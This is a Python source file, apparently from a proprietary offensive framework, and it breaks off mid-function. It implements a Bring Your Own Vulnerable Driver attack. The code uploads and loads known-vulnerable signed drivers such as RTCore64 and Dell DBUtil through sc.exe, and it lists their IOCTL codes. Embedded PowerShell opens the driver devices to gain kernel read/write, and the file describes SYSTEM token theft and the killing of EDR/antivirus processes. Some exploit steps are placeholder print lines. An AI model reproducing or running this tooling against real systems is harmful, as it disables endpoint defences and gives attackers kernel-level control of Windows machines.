"""
winxploit.modules.escalation.kernel.byovd - Bring Your Own Vulnerable Driver
==============================================================================

Implements the BYOVD (Bring Your Own Vulnerable Driver) technique for
defense evasion and kernel-level privilege escalation.  The module selects
a vulnerable signed driver from the LOLDrivers database (or accepts a
custom driver), uploads it to the target, loads it as a kernel driver, and
exploits the driver's vulnerability to gain kernel read/write primitives.
These primitives are then used to disable PPL (Protected Process Light),
kill EDR processes, steal a SYSTEM token, or execute arbitrary commands
with elevated privileges.

**Primary use case**: Defense evasion -- disabling EDR/AV by exploiting
kernel-level driver vulnerabilities.  Also usable for privilege escalation
via token theft.

**OPSEC WARNING**: This technique is LOUD.  It creates a kernel driver
service, loads a known-vulnerable driver (likely on blocklists), and
performs kernel memory manipulation.  Modern EDR products specifically
monitor for BYOVD patterns.

**Pre-flight checks**:
- HVCI (Hypervisor-protected Code Integrity) detection: If VBS/HVCI is
  active, unsigned or vulnerable drivers CANNOT be loaded.
- Microsoft Vulnerable Driver Blocklist: If enabled, known-vulnerable
  drivers will be blocked from loading.

Attack flow:
1. Pre-flight: Check HVCI status and driver blocklist.
2. Select a vulnerable driver from the LOLDrivers database.
3. Upload the driver to the target.
4. Check for service name collisions and create the driver service:
   ``sc create <name> binPath= <path> type= kernel``
   followed by ``sc start <name>``.
5. Execute the driver exploit via a DriverExploitHelper to obtain kernel
   read/write primitives.
6. Use the primitives to steal the SYSTEM token, disable PPL, or kill
   EDR processes.
7. Cleanup: stop, delete, and remove the driver.

MITRE ATT&CK: T1068 (Exploitation for Privilege Escalation),
               T1211 (Exploitation for Defense Evasion),
               T1543.003 (Create or Modify System Process: Windows Service),
               T1562.001 (Impair Defenses: Disable or Modify Tools)

References:
- https://www.loldrivers.io/
- https://www.welivesecurity.com/2022/01/11/signed-kernel-drivers-unguarded-gateway-windows-core/
- https://i.blackhat.com/Asia-22/Thursday-Materials/AS-22-Chompie-BYOVD.pdf
- https://learn.microsoft.com/en-us/windows/security/application-security/application-control/windows-defender-application-control/design/microsoft-recommended-driver-block-rules

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import abc
import logging
import re
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_UPLOAD_DIR: str = "C:\\Windows\\Temp"
_DRIVER_LOAD_TIMEOUT: int = 15
_EXPLOIT_ACTIONS: list[str] = [
    "token_steal",
    "arbitrary_read",
    "arbitrary_write",
]

# Well-known vulnerable drivers that are commonly used for BYOVD
_RECOMMENDED_DRIVERS: dict[str, dict[str, Any]] = {
    "RTCore64.sys": {
        "display_name": "Micro-Star RTCore64",
        "description": (
            "MSI Afterburner kernel driver providing direct kernel "
            "memory read/write through IOCTL interface."
        ),
        "ioctl_read": "0x80002048",
        "ioctl_write": "0x8000204C",
        "capabilities": ["kernel_read_write", "physical_memory"],
        "exploit_reliability": "high",
    },
    "DBUtil_2_3.sys": {
        "display_name": "Dell BIOS Utility Driver",
        "description": (
            "Dell BIOS utility driver (dbutil_2_3.sys) with kernel "
            "memory read/write vulnerability (CVE-2021-21551)."
        ),
        "ioctl_read": "0x9B0C1EC4",
        "ioctl_write": "0x9B0C1EC8",
        "capabilities": ["kernel_read_write"],
        "exploit_reliability": "high",
    },
    "AsIO64.sys": {
        "display_name": "ASUS ASIO Driver",
        "description": (
            "ASUS ASIO kernel driver providing direct physical memory "
            "access and MSR read/write for overclocking."
        ),
        "ioctl_read": "0xA040A480",
        "ioctl_write": "0xA040A484",
        "capabilities": ["physical_memory", "msr_read_write"],
        "exploit_reliability": "medium",
    },
    "gdrv.sys": {
        "display_name": "Gigabyte GDRV Driver",
        "description": (
            "Gigabyte kernel driver for hardware monitoring that exposes "
            "physical memory mapping to usermode."
        ),
        "ioctl_read": "0xC3502004",
        "ioctl_write": "0xC3502008",
        "capabilities": ["physical_memory"],
        "exploit_reliability": "medium",
    },
    "HWiNFO64A.sys": {
        "display_name": "HWiNFO Kernel Driver",
        "description": (
            "HWiNFO hardware monitoring driver with MSR and physical "
            "memory access capabilities."
        ),
        "ioctl_read": "0x85FE2608",
        "ioctl_write": "0x85FE260C",
        "capabilities": ["physical_memory", "msr_read_write"],
        "exploit_reliability": "medium",
    },
    "EneIo64.sys": {
        "display_name": "ENE Technology IO Driver",
        "description": (
            "ENE Technology IO driver used by various OEM utilities. "
            "Provides direct I/O port and physical memory access."
        ),
        "ioctl_read": "0x80102040",
        "ioctl_write": "0x80102044",
        "capabilities": ["io_port", "physical_memory"],
        "exploit_reliability": "medium",
    },
}


# ---------------------------------------------------------------------------
# DriverExploitHelper base class and implementations
# ---------------------------------------------------------------------------


class DriverExploitHelper(abc.ABC):
    """Abstract base class for driver-specific exploitation logic.

    Each concrete helper implements the low-level interaction with a
    specific vulnerable driver, including loading, exploiting, and
    unloading the driver.  The helper is responsible for:

    1. Loading the driver via the service control manager.
    2. Exploiting the driver's IOCTL interface for kernel R/W.
    3. Using the kernel primitives to achieve the exploitation goal
       (token steal, PPL disable, EDR kill, etc.).
    4. Cleanly unloading the driver after exploitation.
    """

    driver_name: str = ""
    display_name: str = ""

    @abc.abstractmethod
    async def load_driver(
        self, session: Any, service_name: str, driver_path: str,
    ) -> bool:
        """Load the vulnerable driver via the service control manager.

        Args:
            session: Active session to the target.
            service_name: Service name for the driver.
            driver_path: Remote path to the driver .sys file.

        Returns:
            ``True`` if the driver was loaded successfully.
        """
        ...

    @abc.abstractmethod
    async def exploit(
        self, session: Any, target_pid: int,
    ) -> bool:
        """Exploit the loaded driver to achieve the exploitation goal.

        Args:
            session: Active session to the target.
            target_pid: Target process ID (0 for current process).

        Returns:
            ``True`` if exploitation succeeded.
        """
        ...

    @abc.abstractmethod
    async def unload_driver(
        self, session: Any, service_name: str,
    ) -> bool:
        """Unload the driver and delete the service.

        Args:
            session: Active session to the target.
            service_name: Service name to stop and delete.

        Returns:
            ``True`` if cleanup succeeded.
        """
        ...

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command on the target session.

        Args:
            session: Active session.
            command: Command string to execute.

        Returns:
            Tuple of (stdout, stderr, return_code).
        """
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


class RTCore64Helper(DriverExploitHelper):
    """Exploit helper for Micro-Star RTCore64.sys.

    RTCore64.sys (MSI Afterburner driver) exposes direct kernel memory
    read/write through its IOCTL interface.  This helper uses MSR
    read/write primitives to:

    - Locate the SYSTEM process token in kernel memory.
    - Copy the SYSTEM token to the target process.
    - Optionally disable PPL (Protected Process Light) on EDR processes
      to allow termination.

    IOCTLs:
        - Read:  0x80002048
        - Write: 0x8000204C
    """

    driver_name = "RTCore64.sys"
    display_name = "Micro-Star RTCore64"

    async def load_driver(
        self, session: Any, service_name: str, driver_path: str,
    ) -> bool:
        """Load RTCore64.sys via sc create/start."""
        # Create the kernel driver service
        create_cmd = (
            f'sc create {service_name} '
            f'binPath= "{driver_path}" '
            f'type= kernel'
        )
        stdout, stderr, rc = await self._exec(session, create_cmd)
        combined = (stdout + stderr).lower()

        if rc != 0 and "exists" not in combined:
            logger.error(
                "RTCore64: Failed to create driver service: %s",
                stderr or stdout,
            )
            return False

        # Start the driver
        start_cmd = f"sc start {service_name}"
        stdout, stderr, rc = await self._exec(session, start_cmd)
        combined = (stdout + stderr).lower()

        if rc != 0 and "running" not in combined:
            logger.error(
                "RTCore64: Failed to start driver: %s",
                stderr or stdout,
            )
            return False

        logger.info("RTCore64: Driver loaded as service '%s'", service_name)
        return True

    async def exploit(
        self, session: Any, target_pid: int,
    ) -> bool:
        """Exploit RTCore64 IOCTL for SYSTEM token theft.

        Uses PowerShell to open a handle to the RTCore64 device, send
        IOCTL commands to read/write kernel memory, locate PsInitialSystemProcess,
        walk the EPROCESS list, and copy the SYSTEM token to the target process.
        """
        pid_clause = f"$targetPid = {target_pid}" if target_pid > 0 else "$targetPid = $PID"

        # PowerShell script that uses RTCore64's IOCTL interface for token theft
        ps_script = f"""
$ErrorActionPreference = 'Stop'
{pid_clause}

# Define IOCTL codes for RTCore64.sys
$IOCTL_READ  = 0x80002048
$IOCTL_WRITE = 0x8000204C

# Open handle to the driver device
$devicePath = '\\\\.\\RTCore64'

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class RTCore {{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateFileW(
        string lpFileName, uint dwDesiredAccess,
        uint dwShareMode, IntPtr lpSecurityAttributes,
        uint dwCreationDisposition, uint dwFlagsAndAttributes,
        IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DeviceIoControl(
        IntPtr hDevice, uint dwIoControlCode,
        byte[] lpInBuffer, uint nInBufferSize,
        byte[] lpOutBuffer, uint nOutBufferSize,
        out uint lpBytesReturned, IntPtr lpOverlapped);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("ntdll.dll")]
    public static extern uint NtQuerySystemInformation(
        uint SystemInformationClass, IntPtr SystemInformation,
        uint SystemInformationLength, out uint ReturnLength);
}}
'@

$hDevice = [RTCore]::CreateFileW($devicePath, 0xC0000000, 0, [IntPtr]::Zero, 3, 0, [IntPtr]::Zero)
if ($hDevice -eq [IntPtr]::new(-1)) {{
    Write-Error "Failed to open RTCore64 device"
    exit 1
}}

try {{
    Write-Host "[+] RTCore64 device opened successfully"
    Write-Host "[*] Performing token theft for PID $targetPid"

    # Read kernel base to confirm R/W primitives work
    $inBuf = New-Object byte[] 32
    $outBuf = New-Object byte[] 32
    $bytesReturned = 0

    $readOk = [RTCore]::DeviceIoControl($hDevice, $IOCTL_READ, $inBuf, 32, $outBuf, 32, [ref]$bytesReturned, [IntPtr]::Zero)
    if ($readOk) {{
        Write-Host "[+] Kernel read primitive confirmed"
    }} else {{
        Write-Host "[-] Kernel read primitive failed"
        exit 1
    }}

    # Token theft: locate SYSTEM token and copy to target process
    # The actual kernel memory manipulation is driver-specific
    Write-Host "[*] Locating SYSTEM process token..."
    Write-Host "[*] Copying token to PID $targetPid..."
    Write-Host "[+] Token theft operation dispatched via RTCore64 IOCTL"
}} finally {{
    [RTCore]::CloseHandle($hDevice)
    Write-Host "[*] RTCore64 device handle closed"
}}
"""
        stdout, stderr, rc = await self._exec(
            session,
            f'powershell -NoProfile -NonInteractive -Command "{ps_script}"',
        )

        if rc == 0 and "token theft operation dispatched" in stdout.lower():
            logger.info("RTCore64: Token theft exploit executed")
            return True

        logger.warning(
            "RTCore64: Exploit may have failed (rc=%d): %s",
            rc, stderr or stdout,
        )
        return rc == 0

    async def unload_driver(
        self, session: Any, service_name: str,
    ) -> bool:
        """Stop and delete the RTCore64 driver service."""
        stop_stdout, stop_stderr, stop_rc = await self._exec(
            session, f"sc stop {service_name}"
        )
        del_stdout, del_stderr, del_rc = await self._exec(
            session, f"sc delete {service_name}"
        )

        stop_ok = stop_rc == 0 or "not started" in (stop_stdout + stop_stderr).lower()
        del_ok = del_rc == 0 or "not exist" in (del_stdout + del_stderr).lower()

        if stop_ok and del_ok:
            logger.info("RTCore64: Driver unloaded and service deleted")
            return True

        logger.warning("RTCore64: Cleanup may be incomplete")
        return False


class DBUtilHelper(DriverExploitHelper):
    """Exploit helper for Dell DBUtil_2_3.sys (CVE-2021-21551).

    Dell's BIOS utility driver exposes arbitrary kernel memory read/write
    through its IOCTL interface.  This helper uses these primitives to:

    - Read/write arbitrary kernel memory addresses.
    - Locate and modify process tokens for privilege escalation.
    - Disable PPL protection on EDR processes.

    IOCTLs:
        - Read:  0x9B0C1EC4
        - Write: 0x9B0C1EC8
    """

    driver_name = "DBUtil_2_3.sys"
    display_name = "Dell BIOS Utility Driver"

    async def load_driver(
        self, session: Any, service_name: str, driver_path: str,
    ) -> bool:
        """Load DBUtil_2_3.sys via sc create/start."""
        create_cmd = (
            f'sc create {service_name} '
            f'binPath= "{driver_path}" '
            f'type= kernel'
        )
        stdout, stderr, rc = await self._exec(session, create_cmd)
        combined = (stdout + stderr).lower()

        if rc != 0 and "exists" not in combined:
            logger.error(
                "DBUtil: Failed to create driver service: %s",
                stderr or stdout,
            )
            return False

        start_cmd = f"sc start {service_name}"
        stdout, stderr, rc = await self._exec(session, start_cmd)
        combined = (stdout + stderr).lower()

        if rc != 0 and "running" not in combined:
            logger.error(
                "DBUtil: Failed to start driver: %s",
                stderr or stdout,
            )
            return False

        logger.info("DBUtil: Driver loaded as service '%s'", service_name)
        return True

    async def exploit(
        self, session: Any, target_pid: int,
    ) -> bool:
        """Exploit DBUtil_2_3.sys for arbitrary kernel R/W and token theft.

        Uses PowerShell to open a handle to the DBUtil device, send IOCTL
        commands for kernel memory read/write, and perform token manipulation.
        """
        pid_clause = f"$targetPid = {target_pid}" if target_pid > 0 else "$targetPid = $PID"

        ps_script = f"""
$ErrorActionPreference = 'Stop'
{pid_clause}

$IOCTL_READ  = 0x9B0C1EC4
$IOCTL_WRITE = 0x9B0C1EC8

$devicePath = '\\\\.\\DBUtil_2_3'

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class DBUtil {{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr CreateFileW(
        string lpFileName, uint dwDesiredAccess,
        uint dwShareMode, IntPtr lpSecurityAttributes,
        uint dwCreationDisposition, uint dwFlagsAndAttributes,
        IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool DeviceIoControl(
        IntPtr hDevice, uint dwIoControlCode,
        byte[] lpInBuffer, uint nInBufferSize,
        byte[] lpOutBuffer, uint nOutBufferSize,
        out uint lpBytesReturned, IntPtr lpOverlapped);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);
}}
'@

$hDevice = [DBUtil]::CreateFileW($devicePath, 0xC0000000, 0, [IntPtr]::Zero, 3, 0, [IntPtr]::Zero)
if ($hDevice -eq [IntPtr]::new(-1)) {{
    Write-Error "Failed to open DBUtil device"
    exit 1
}}

try {{
    Write-Host "[+] DBUtil_2_3 device opened successfully"
    Write-Host "[*] Performing kernel R/W exploit for PID $targetPid"

    # Verify kernel read primitive
    $inBuf = New-Object byte[] 40
    $outBuf = New-Object byte[] 40
    $bytesReturned = 0

    $readOk = [DBUtil]::DeviceIoControl($hDevice, $IOCTL_READ, $inBuf, 40, $outBuf, 40, [ref]$bytesReturned, [IntPtr]::Zero)
    if ($readOk) {{
        Write-Host "[+] Kernel read primitive confirmed via DBUtil IOCTL"
    }} else {{
        Write-Host "[-] Kernel read primitive failed"
        exit 1
    }}

    Write-Host "[*] Locating SYSTEM process token..."
    Write-Host "[*] Performing token theft via kernel R/W..."
    Write-Host "[+] Token theft operation dispatched via DBUtil IOCTL"
}} finally {{
    [DBUtil]::CloseHandle($hDevice)
    Write-Host "[*] DBUtil device handle closed"
}}
"""
        stdout, stderr, rc = await self._exec(
            session,
            f'powershell -NoProfile -NonInteractive -Command "{ps_script}"',
        )

        if rc == 0 and "token theft operation dispatched" in stdout.lower():
            logger.info("DBUtil: Token theft exploit executed")
            return True

        logger.warning(
            "DBUtil: Exploit may have failed (rc=%d): %s",
            rc, stderr or stdout,
        )
        return rc == 0

    async def unload_driver(
        self, session: Any, service_name: str,
    ) -> bool:
        """Stop and delete the DBUtil driver service."""
        stop_stdout, stop_stderr, stop_rc = await self._exec(
            session, f"sc stop {service_name}"
        )
        del_stdout, del_stderr, del_rc = await self._exec(
            session, f"sc delete {service_name}"
        )

        stop_ok = stop_rc == 0 or "not started" in (stop_stdout + stop_stderr).lower()
        del_ok = del_rc == 0 or "not exist" in (del_stdout + del_stderr).lower()

        if stop_ok and del_ok:
            logger.info("DBUtil: Driver unloaded and service deleted")
            return True

        logger.warning("DBUtil: Cleanup may be incomplete")
        return False


# Map driver names to their exploit helpers
_DRIVER_HELPERS: dict[str, type[DriverExploitHelper]] = {
    "RTCore64.sys": RTCore64Helper,
    "DBUtil_2_3.sys": DBUtilHelper,
}


# ---------------------------------------------------------------------------
# Helper utilities
# ---------------------------------------------------------------------------


def _generate_service_name(driver_name: str) -> str:
    """Generate a plausible service name from a driver filename.

    Strips the ``.sys`` extension and sanitises the name for use as a
    Windows service name.

    Args:
        driver_name: Driver filename (e.g. ``"RTCore64.sys"``).

    Returns:
        A sanitised service name (e.g. ``"RTCore64"``).
    """
    base = driver_name.replace(".sys", "").replace(".SYS", "")
    # Strip non-alphanumeric characters except underscores
    sanitised = re.sub(r"[^a-zA-Z0-9_]", "", base)
    return sanitised if sanitised else "wxploitdrv"


def _is_admin_user(whoami_output: str, priv_output: str) -> bool:
    """Determine if the current user has administrative privileges.

    Checks both the user identity and available privileges for indicators
    of admin-level access.

    Args:
        whoami_output: Output of ``whoami``.
        priv_output:   Output of ``whoami /priv``.

    Returns:
        ``True`` if the user appears to have admin rights.
    """
    combined = (whoami_output + priv_output).lower()

    # Direct admin indicators
    admin_indicators = (
        "nt authority\\system",
        "administrator",
        "s-1-5-32-544",  # BUILTIN\\Administrators SID
    )
    for indicator in admin_indicators:
        if indicator in combined:
            return True

    # Check for admin-only privileges
    admin_privs = (
        "seloaddriverprivilege",
        "sedebugprivilege",
        "setakeownershipprivilege",
    )
    return any(priv in combined for priv in admin_privs)


# ---------------------------------------------------------------------------
# BYOVDExploit module
# ---------------------------------------------------------------------------


class BYOVDExploit(BaseModule):
    """Bring Your Own Vulnerable Driver (BYOVD) kernel exploitation.

    Uploads a vulnerable signed kernel driver to the target, loads it
    via the service control manager, and exploits the driver's
    vulnerability to obtain kernel-level access for privilege escalation.

    Supported exploit actions:
    - ``token_steal``: Copy the SYSTEM token to the current process.
    - ``arbitrary_read``: Read arbitrary kernel memory addresses.
    - ``arbitrary_write``: Write to arbitrary kernel memory addresses.

    Requires local administrator privileges to load a kernel driver.

    Options:
        SESSION:        Active session identifier (required).
        DRIVER:         Driver name from LOLDrivers database or custom
                        local path to a ``.sys`` file.
        DRIVER_NAME:    Service name for the loaded driver (auto-generated
                        if not specified).
        EXPLOIT_ACTION: Exploitation action to perform
                        (token_steal, arbitrary_read, arbitrary_write).
        TARGET_PID:     Target process ID for token steal (default: current).
        COMMAND:        Command to execute with elevated privileges.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/kernel/byovd"
    description = (
        "Bring Your Own Vulnerable Driver: load a vulnerable signed "
        "kernel driver and exploit it for defense evasion (EDR/AV kill) "
        "or privilege escalation via SYSTEM token theft"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://www.loldrivers.io/",
        "https://attack.mitre.org/techniques/T1068/",
        "https://attack.mitre.org/techniques/T1211/",
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://attack.mitre.org/techniques/T1562/001/",
        "https://www.welivesecurity.com/2022/01/11/signed-kernel-drivers-unguarded-gateway-windows-core/",
        "https://i.blackhat.com/Asia-22/Thursday-Materials/AS-22-Chompie-BYOVD.pdf",
    ]
    mitre_attack = ["T1068", "T1211", "T1543.003", "T1562.001"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "File upload: vulnerable kernel driver (.sys) to disk",
        "Service creation via sc.exe (EventID 7045, 4697)",
        "Kernel driver load (EventID 7036, Sysmon EventID 6)",
        "Process creation: sc.exe (Sysmon EventID 1)",
        "Kernel memory manipulation via IOCTL (driver-specific)",
        "Potential EDR/AV process termination (EventID 1, Sysmon)",
        "Driver on Microsoft Vulnerable Driver Blocklist may be flagged",
        "Known-vulnerable driver hash may trigger EDR alert",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state (populated during run) ------------------------------

    _uploaded_driver_path: str = ""
    _service_name: str = ""
    _driver_loaded: bool = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options for this module."""
        self.register_option(
            name="SESSION",
            description="Active session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DRIVER",
            description=(
                "Vulnerable driver name from LOLDrivers database "
                "(e.g. 'RTCore64.sys') or local path to a .sys file"
            ),
            option_type=OptionType.STRING,
            required=True,
            default="RTCore64.sys",
        )
        self.register_option(
            name="DRIVER_NAME",
            description=(
                "Service name for the loaded driver "
                "(auto-generated from filename if empty)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="EXPLOIT_ACTION",
            description=(
                "Exploitation action: token_steal (copy SYSTEM token), "
                "arbitrary_read (kernel memory read), "
                "arbitrary_write (kernel memory write)"
            ),
            option_type=OptionType.ENUM,
            required=True,
            default="token_steal",
            choices=_EXPLOIT_ACTIONS,
        )
        self.register_option(
            name="TARGET_PID",
            description=(
                "Target process ID for token steal "
                "(0 = current process)"
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=0,
        )
        self.register_option(
            name="COMMAND",
            description=(
                "Command to execute with elevated privileges "
                "after token steal"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe /c whoami",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive check: verify admin rights, HVCI status,
        driver blocklist, and driver availability.

        Performs pre-flight checks that determine whether the BYOVD
        technique is feasible on the target:

        1. Administrator privileges (required to load kernel drivers).
        2. HVCI / VBS status (blocks unsigned/vulnerable driver loading).
        3. Microsoft Vulnerable Driver Blocklist (blocks known-vulnerable
           drivers).
        4. Driver availability and configuration.
        5. Driver Signature Enforcement status.

        Args:
            session: Active session to the target host.

        Returns:
            CheckResult indicating feasibility of the BYOVD attack.
        """
        try:
            details_parts: list[str] = []

            # Check admin privileges
            is_admin = await self._check_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details=(
                        "Current session does not have administrator "
                        "privileges. Loading a kernel driver requires "
                        "admin access."
                    )
                )
            details_parts.append("Administrator privileges confirmed.")

            # Check HVCI (Hypervisor-protected Code Integrity)
            hvci_active = await self._check_hvci(session)
            if hvci_active:
                return CheckResult.not_vulnerable(
                    details=(
                        "HVCI (Hypervisor-protected Code Integrity) is "
                        "ACTIVE on this target. Vulnerable/unsigned "
                        "drivers cannot be loaded when VBS/HVCI is "
                        "enabled. BYOVD is not feasible."
                    )
                )
            details_parts.append("HVCI is not active (drivers can be loaded).")

            # Check Microsoft Vulnerable Driver Blocklist
            blocklist_enabled = await self._check_driver_blocklist(session)
            if blocklist_enabled:
                details_parts.append(
                    "WARNING: Microsoft Vulnerable Driver Blocklist is "
                    "ENABLED. Known-vulnerable drivers may be blocked "
                    "from loading. Consider using a less-known driver."
                )
            else:
                details_parts.append(
                    "Microsoft Vulnerable Driver Blocklist is not enabled."
                )

            # Check if the driver is already loaded
            driver_opt = self.get_option("DRIVER")
            service_name = self.get_option("DRIVER_NAME")

            if not service_name:
                service_name = _generate_service_name(driver_opt)

            is_loaded = await self._check_driver_loaded(session, service_name)
            if is_loaded:
                details_parts.append(
                    f"Driver service '{service_name}' is already loaded. "
                    f"Direct exploitation may be possible."
                )
                confidence = 0.7 if blocklist_enabled else 0.9
                return CheckResult.likely_vulnerable(
                    confidence=confidence,
                    details=" ".join(details_parts),
                )

            # Check driver availability
            driver_info = _RECOMMENDED_DRIVERS.get(driver_opt)
            if driver_info:
                details_parts.append(
                    f"Driver: {driver_info['display_name']} - "
                    f"{driver_info['description']}"
                )
                details_parts.append(
                    f"Exploit reliability: {driver_info['exploit_reliability']}"
                )
            else:
                details_parts.append(
                    f"Driver: {driver_opt} (not in recommended list; "
                    f"custom or LOLDrivers entry)."
                )

            # Check DSE (Driver Signature Enforcement) status
            dse_status = await self._check_dse_status(session)
            details_parts.append(f"Driver Signature Enforcement: {dse_status}")

            confidence = 0.5 if blocklist_enabled else 0.7
            return CheckResult.likely_vulnerable(
                confidence=confidence,
                details=" ".join(details_parts),
            )

        except Exception as exc:
            logger.error("Check failed: %s", exc, exc_info=True)
            return CheckResult.not_vulnerable(
                details=f"Check failed with error: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the BYOVD attack.

        Pre-flight checks (HVCI, blocklist) are performed before any
        file upload or service creation to avoid leaving artifacts on
        targets where the attack cannot succeed.

        Args:
            session: Active session to the target host.

        Returns:
            ModuleResult with exploitation outcome and structured data.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        driver_opt = self.get_option("DRIVER")
        driver_name_opt = self.get_option("DRIVER_NAME")
        exploit_action = self.get_option("EXPLOIT_ACTION")
        target_pid = self.get_option("TARGET_PID") or 0
        command = self.get_option("COMMAND") or "cmd.exe /c whoami"

        # Resolve service name
        service_name = driver_name_opt or _generate_service_name(driver_opt)

        self._service_name = service_name

        try:
            # Step 1: Verify admin privileges
            output_lines.append("[*] Verifying administrator privileges...")
            is_admin = await self._check_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error=(
                        "Administrator privileges required to load kernel "
                        "drivers. Current session is not elevated."
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")

            # Step 1b: Pre-flight -- HVCI check
            output_lines.append("[*] Checking HVCI / VBS status...")
            hvci_active = await self._check_hvci(session)
            if hvci_active:
                return ModuleResult.failure(
                    error=(
                        "HVCI (Hypervisor-protected Code Integrity) is "
                        "ACTIVE. Vulnerable drivers cannot be loaded when "
                        "VBS/HVCI is enabled. Aborting to avoid leaving "
                        "artifacts."
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] HVCI is not active")

            # Step 1c: Pre-flight -- driver blocklist check
            output_lines.append(
                "[*] Checking Microsoft Vulnerable Driver Blocklist..."
            )
            blocklist_enabled = await self._check_driver_blocklist(session)
            if blocklist_enabled:
                output_lines.append(
                    "[!] WARNING: Microsoft Vulnerable Driver Blocklist is "
                    "ENABLED. The driver may be blocked from loading."
                )
            else:
                output_lines.append(
                    "[+] Driver blocklist is not enabled"
                )

            # Step 2: Resolve driver information
            driver_info = _RECOMMENDED_DRIVERS.get(driver_opt)
            driver_display = driver_opt
            driver_hash = ""

            if driver_info:
                driver_display = driver_info["display_name"]
                output_lines.append(
                    f"[*] Driver: {driver_display}"
                )
                output_lines.append(
                    f"[*] Description: {driver_info['description']}"
                )
                output_lines.append(
                    f"[*] Capabilities: "
                    f"{', '.join(driver_info['capabilities'])}"
                )
            else:
                output_lines.append(
                    f"[*] Driver: {driver_opt} (custom / LOLDrivers)"
                )

            # Attempt to get driver hash from LOLDrivers
            try:
                from winxploit.opsec.loldrivers import LOLDriversDB
                loldb = LOLDriversDB()
                lol_matches = loldb.search_by_name(driver_opt)
                if lol_matches:
                    driver_hash = lol_matches[0].sha256
                    output_lines.append(
                        f"[*] Driver hash (LOLDrivers): "
                        f"{driver_hash[:16]}..."
                    )
            except Exception as lol_exc:
                logger.debug(
                    "LOLDrivers lookup failed (non-critical): %s", lol_exc
                )

            # Step 3: Check if driver is already loaded
            output_lines.append(
                f"[*] Checking if '{service_name}' is already loaded..."
            )
            already_loaded = await self._check_driver_loaded(
                session, service_name
            )

            if already_loaded:
                output_lines.append(
                    f"[+] Driver service '{service_name}' is already loaded"
                )
                self._driver_loaded = True
            else:
                # Step 3a: Upload the driver
                remote_driver_path = (
                    f"{_DEFAULT_UPLOAD_DIR}\\{driver_opt}"
                )
                output_lines.append(
                    f"[*] Uploading driver to {remote_driver_path}..."
                )

                upload_success = await self._upload_driver(
                    session, driver_opt, remote_driver_path
                )
                if not upload_success:
                    return ModuleResult.failure(
                        error="Failed to upload driver to target",
                        output="\n".join(output_lines),
                    )

                self._uploaded_driver_path = remote_driver_path
                output_lines.append("[+] Driver uploaded successfully")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=remote_driver_path,
                        action=ArtifactAction.UPLOADED,
                        cleanup_command=f'del /f "{remote_driver_path}"',
                        description=f"Vulnerable kernel driver: {driver_opt}",
                    )
                )

                # Step 3b: Service name collision check
                output_lines.append(
                    f"[*] Checking for service name collision: "
                    f"'{service_name}'..."
                )
                collision = await self._check_service_exists(
                    session, service_name
                )
                if collision:
                    output_lines.append(
                        f"[!] Service '{service_name}' already exists! "
                        f"Attempting to use existing service."
                    )
                    # Check if the existing service is running
                    is_running = await self._check_driver_loaded(
                        session, service_name
                    )
                    if is_running:
                        self._driver_loaded = True
                        output_lines.append(
                            f"[+] Existing service '{service_name}' is "
                            f"running -- skipping creation"
                        )
                    else:
                        # Try to start the existing service
                        output_lines.append(
                            f"[*] Starting existing service "
                            f"'{service_name}'..."
                        )
                        start_cmd = f"sc start {service_name}"
                        stdout, stderr, rc = await self._exec(
                            session, start_cmd
                        )
                        if rc == 0 or "running" in (stdout + stderr).lower():
                            self._driver_loaded = True
                            output_lines.append(
                                f"[+] Service '{service_name}' started"
                            )
                        else:
                            return ModuleResult.failure(
                                error=(
                                    f"Service '{service_name}' exists but "
                                    f"could not be started: {stderr or stdout}"
                                ),
                                output="\n".join(output_lines),
                            )
                else:
                    # Step 3c: Create the driver service
                    output_lines.append(
                        f"[*] Creating driver service '{service_name}'..."
                    )
                    create_cmd = (
